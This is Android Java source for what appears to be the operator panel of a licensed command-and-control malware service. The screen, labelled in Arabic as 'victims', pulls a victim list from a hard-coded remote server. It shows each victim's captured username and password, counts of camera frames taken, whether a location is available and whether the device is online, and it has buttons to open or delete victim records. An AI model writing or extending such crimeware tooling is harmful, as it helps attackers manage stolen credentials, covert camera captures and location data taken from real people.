package com.panel.c2;

import android.app.AlertDialog;
import android.content.Intent;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Base64;
import android.view.Gravity;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Date;
import java.util.List;
import java.util.Locale;

public class VictimsActivity extends AppCompatActivity {
    private static final String SERVER = "https://seh-2.onrender.com";
    private final Handler ui = new Handler(Looper.getMainLooper());
    private LinearLayout listView;
    private TextView countView;

    private String getLicenseKey() {
        String enc = getSharedPreferences("panel", MODE_PRIVATE).getString("license_key", "");
        if (enc.isEmpty()) return "";
        try {
            return new String(Base64.decode(enc, Base64.DEFAULT), StandardCharsets.UTF_8);
        } catch (Exception e) { return ""; }
    }

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(Color.parseColor("#07070A"));

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(44, 56, 44, 80);

        LinearLayout headerRow = new LinearLayout(this);
        headerRow.setOrientation(LinearLayout.HORIZONTAL);
        headerRow.setGravity(Gravity.CENTER_VERTICAL);

        GradientDrawable backBg = new GradientDrawable();
        backBg.setColor(Color.parseColor("#1A1A24"));
        backBg.setCornerRadius(20);

        Button backBtn = new Button(this);
        backBtn.setText("رجوع");
        backBtn.setTextColor(Color.WHITE);
        backBtn.setTextSize(13);
        backBtn.setBackground(backBg);
        backBtn.setPadding(30, 0, 30, 0);
        backBtn.setOnClickListener(v -> finish());
        headerRow.addView(backBtn);

        TextView title = new TextView(this);
        title.setText("  الضحايا");
        title.setTextColor(Color.WHITE);
        title.setTextSize(22);
        title.setTypeface(null, Typeface.BOLD);
        headerRow.addView(title);

        root.addView(headerRow);

        countView = new TextView(this);
        countView.setText("جاري التحميل...");
        countView.setTextColor(Color.parseColor("#6C6C7A"));
        countView.setTextSize(13);
        countView.setPadding(0, 16, 0, 16);
        root.addView(countView);

        GradientDrawable refBg = new GradientDrawable();
        refBg.setColor(Color.parseColor("#0A84FF"));
        refBg.setCornerRadius(20);

        Button refresh = new Button(this);
        refresh.setText("تحديث");
        refresh.setTextColor(Color.WHITE);
        refresh.setTextSize(13);
        refresh.setTypeface(null, Typeface.BOLD);
        refresh.setBackground(refBg);
        refresh.setOnClickListener(v -> loadVictims());
        root.addView(refresh);

        listView = new LinearLayout(this);
        listView.setOrientation(LinearLayout.VERTICAL);
        listView.setPadding(0, 20, 0, 0);
        root.addView(listView);

        scroll.addView(root);
        setContentView(scroll);

        loadVictims();
    }

    @Override
    protected void onResume() {
        super.onResume();
        loadVictims();
    }

    private void loadVictims() {
        listView.removeAllViews();
        countView.setText("جاري التحميل...");

        new Thread(() -> {
            try {
                String licenseKey = getLicenseKey();
                if (licenseKey.isEmpty()) {
                    ui.post(() -> {
                        countView.setText("غير مفعل");
                        Toast.makeText(this, "المفتاح غير موجود", Toast.LENGTH_SHORT).show();
                    });
                    return;
                }

                HttpURLConnection c = (HttpURLConnection) new URL(SERVER + "/api/victims").openConnection();
                c.setRequestMethod("GET");
                c.setRequestProperty("x-license-key", licenseKey);
                c.setConnectTimeout(15000);
                c.setReadTimeout(15000);

                int code = c.getResponseCode();
                if (code != 200) {
                    ui.post(() -> {
                        countView.setText("خطأ في الاتصال (" + code + ")");
                        listView.removeAllViews();
                        TextView t = new TextView(this);
                        t.setText("فشل الاتصال. كود: " + code);
                        t.setTextColor(Color.parseColor("#FF4444"));
                        t.setTextSize(14);
                        t.setGravity(Gravity.CENTER);
                        t.setPadding(0, 40, 0, 0);
                        listView.addView(t);
                    });
                    return;
                }

                BufferedReader r = new BufferedReader(
                        new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
                StringBuilder sb = new StringBuilder();
                String line;
                while ((line = r.readLine()) != null) sb.append(line);
                r.close();

                JSONArray arr = new JSONArray(sb.toString());
                ui.post(() -> renderVictims(arr));
            } catch (Exception e) {
                ui.post(() -> {
                    countView.setText("تعذر الاتصال");
                    listView.removeAllViews();
                    TextView t = new TextView(this);
                    t.setText("تعذر الاتصال بالسيرفر\nالسبب: " + e.getMessage());
                    t.setTextColor(Color.parseColor("#FF4444"));
                    t.setTextSize(14);
                    t.setGravity(Gravity.CENTER);
                    t.setPadding(0, 40, 0, 0);
                    listView.addView(t);
                });
            }
        }).start();
    }

    private void renderVictims(JSONArray arr) {
        listView.removeAllViews();
        countView.setText(arr.length() + " ضحية");

        try {
            if (arr.length() == 0) {
                TextView empty = new TextView(this);
                empty.setText("لا يوجد ضحايا بعد");
                empty.setTextColor(Color.parseColor("#6C6C7A"));
                empty.setTextSize(14);
                empty.setGravity(Gravity.CENTER);
                empty.setPadding(0, 40, 0, 0);
                listView.addView(empty);
                return;
            }

            List<JSONObject> sorted = new ArrayList<>();
            for (int i = 0; i < arr.length(); i++) {
                sorted.add(arr.getJSONObject(i));
            }
            Collections.sort(sorted, (a, b) ->
                    Long.compare(b.optLong("created", 0), a.optLong("created", 0)));

            for (JSONObject v : sorted) {
                String id = v.getString("id");
                String type = v.optString("type", "camera");
                int creds = v.getInt("credsCount");
                int frames = v.getInt("framesCount");
                boolean hasLoc = v.optBoolean("hasLocation", false);
                boolean online = v.optBoolean("online", false);
                long created = v.optLong("created", System.currentTimeMillis());

                GradientDrawable bg = new GradientDrawable();
                bg.setColor(Color.parseColor("#111116"));
                bg.setCornerRadius(32);
                bg.setStroke(1, Color.parseColor("#1E1E28"));

                LinearLayout card = new LinearLayout(this);
                card.setOrientation(LinearLayout.VERTICAL);
                card.setBackground(bg);
                card.setPadding(32, 32, 32, 32);
                LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
                lp.setMargins(0, 0, 0, 20);
                card.setLayoutParams(lp);

                LinearLayout typeRow = new LinearLayout(this);
                typeRow.setOrientation(LinearLayout.HORIZONTAL);
                typeRow.setGravity(Gravity.CENTER_VERTICAL);

                GradientDrawable typeBg = new GradientDrawable();
                typeBg.setColor(Color.parseColor("#1A1A24"));
                typeBg.setCornerRadius(50);
                TextView typeView = new TextView(this);
                typeView.setText(type.toUpperCase());
                typeView.setTextColor(Color.parseColor("#0A84FF"));
                typeView.setTextSize(11);
                typeView.setTypeface(null, Typeface.BOLD);
                typeView.setPadding(20, 8, 20, 8);
                typeView.setBackground(typeBg);
                typeRow.addView(typeView);

                GradientDrawable statusBg = new GradientDrawable();
                statusBg.setColor(Color.parseColor(online ? "#0E2A1C" : "#1E1E28"));
                statusBg.setCornerRadius(50);
                if (online) statusBg.setStroke(2, Color.parseColor("#34C759"));
                else statusBg.setStroke(2, Color.parseColor("#444450"));

                TextView statusView = new TextView(this);
                statusView.setText(online ? "متصل" : "غير متصل");
                statusView.setTextColor(Color.parseColor(online ? "#34C759" : "#888888"));
                statusView.setTextSize(10);
                statusView.setTypeface(null, Typeface.BOLD);
                statusView.setPadding(20, 8, 20, 8);
                statusView.setBackground(statusBg);
                LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
                slp.setMargins(10, 0, 0, 0);
                statusView.setLayoutParams(slp);
                typeRow.addView(statusView);

                TextView dateView = new TextView(this);
                dateView.setText("  " + new SimpleDateFormat("dd/MM HH:mm", Locale.getDefault())
                        .format(new Date(created)));
                dateView.setTextColor(Color.parseColor("#6C6C7A"));
                dateView.setTextSize(11);
                typeRow.addView(dateView);

                card.addView(typeRow);

                TextView idView = new TextView(this);
                idView.setText("ID: " + id);
                idView.setTextColor(Color.WHITE);
                idView.setTextSize(15);
                idView.setTypeface(null, Typeface.BOLD);
                idView.setPadding(0, 14, 0, 0);
                card.addView(idView);

                StringBuilder summary = new StringBuilder();
                summary.append("بيانات: ").append(creds).append("   صور: ").append(frames);
                if (hasLoc) summary.append("   موقع متوفر");
                TextView summaryView = new TextView(this);
                summaryView.setText(summary.toString());
                summaryView.setTextColor(Color.parseColor("#A0A0B0"));
                summaryView.setTextSize(13);
                summaryView.setPadding(0, 10, 0, 0);
                card.addView(summaryView);

                if (v.has("lastCred") && !v.isNull("lastCred")) {
                    JSONObject lc = v.getJSONObject("lastCred");
                    GradientDrawable credBg = new GradientDrawable();
                    credBg.setColor(Color.parseColor("#0A0A0F"));
                    credBg.setCornerRadius(16);
                    credBg.setStroke(1, Color.parseColor("#1E1E28"));
                    TextView credView = new TextView(this);
                    credView.setText("User: " + lc.optString("u", "-") + "  |  Pass: " + lc.optString("p", "-"));
                    credView.setTextColor(Color.parseColor("#FFAA00"));
                    credView.setTextSize(12);
                    credView.setPadding(20, 16, 20, 16);
                    credView.setBackground(credBg);
                    LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                            ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
                    clp.setMargins(0, 14, 0, 0);
                    credView.setLayoutParams(clp);
                    card.addView(credView);
                }

                LinearLayout btnRow = new LinearLayout(this);
                btnRow.setOrientation(LinearLayout.HORIZONTAL);
                LinearLayout.LayoutParams brlp = new LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
                brlp.setMargins(0, 18, 0, 0);
                btnRow.setLayoutParams(brlp);

                GradientDrawable openBg = new GradientDrawable();
                openBg.setColor(Color.parseColor("#34C759"));
                openBg.setCornerRadius(20);

                Button open = new Button(this);
                open.setText("عرض");
                open.setTextColor(Color.WHITE);
                open.setTextSize(13);
                open.setTypeface(null, Typeface.BOLD);
                open.setBackground(openBg);
                LinearLayout.LayoutParams olp = new LinearLayout.LayoutParams(
                        0, ViewGroup.LayoutParams.WRAP_CONTENT, 2);
                olp.setMargins(0, 0, 8, 0);
                open.setLayoutParams(olp);
                open.setOnClickListener(x -> {
                    Intent i2 = new Intent(VictimsActivity.this, VictimActivity.class);
                    i2.putExtra("id", id);
                    startActivity(i2);
                });
                btnRow.addView(open);

                GradientDrawable delBg = new GradientDrawable();
                delBg.setColor(Color.parseColor("#FF3B30"));
                delBg.setCornerRadius(20);

                Button del = new Button(this);
                del.setText("حذف");
                del.setTextColor(Color.WHITE);
                del.setTextSize(13);
                del.setTypeface(null, Typeface.BOLD);
                del.setBackground(delBg);
                LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(
                        0, ViewGroup.LayoutParams.WRAP_CONTENT, 1);
                dlp.setMargins(8, 0, 0, 0);
                del.setLayoutParams(dlp);
                del.setOnClickListener(x -> confirmDelete(id));
                btnRow.addView(del);

                card.addView(btnRow);
                listView.addView(card);
            }
        } catch (Exception e) { e.printStackTrace(); }
    }

    private void confirmDelete(String id) {
        new AlertDialog.Builder(this)
                .setTitle("حذف ضحية")
                .setMessage("هل أنت متأكد من حذف الضحية " + id + "؟")
                .setPositiveButton("حذف", (d, w) -> deleteVictim(id))
                .setNegativeButton("إلغاء", null)
                .show();
    }

    private void deleteVictim(String id) {
        new Thread(() -> {
            try {
                String licenseKey = getLicenseKey();
                HttpURLConnection c = (HttpURLConnection)
                        new URL(SERVER + "/api/victim/" + id).openConnection();
                c.setRequestMethod("DELETE");
                if (!licenseKey.isEmpty()) c.setRequestProperty("x-license-key", licenseKey);
                c.setConnectTimeout(10000);
                c.setReadTimeout(10000);
                c.getResponseCode();

                ui.post(() -> {
                    Toast.makeText(VictimsActivity.this, "تم حذف الضحية", Toast.LENGTH_SHORT).show();
                    loadVictims();
                });
            } catch (Exception e) {
                ui.post(() -> Toast.makeText(VictimsActivity.this,
                        "فشل الحذف", Toast.LENGTH_SHORT).show());
            }
        }).start();
    }
}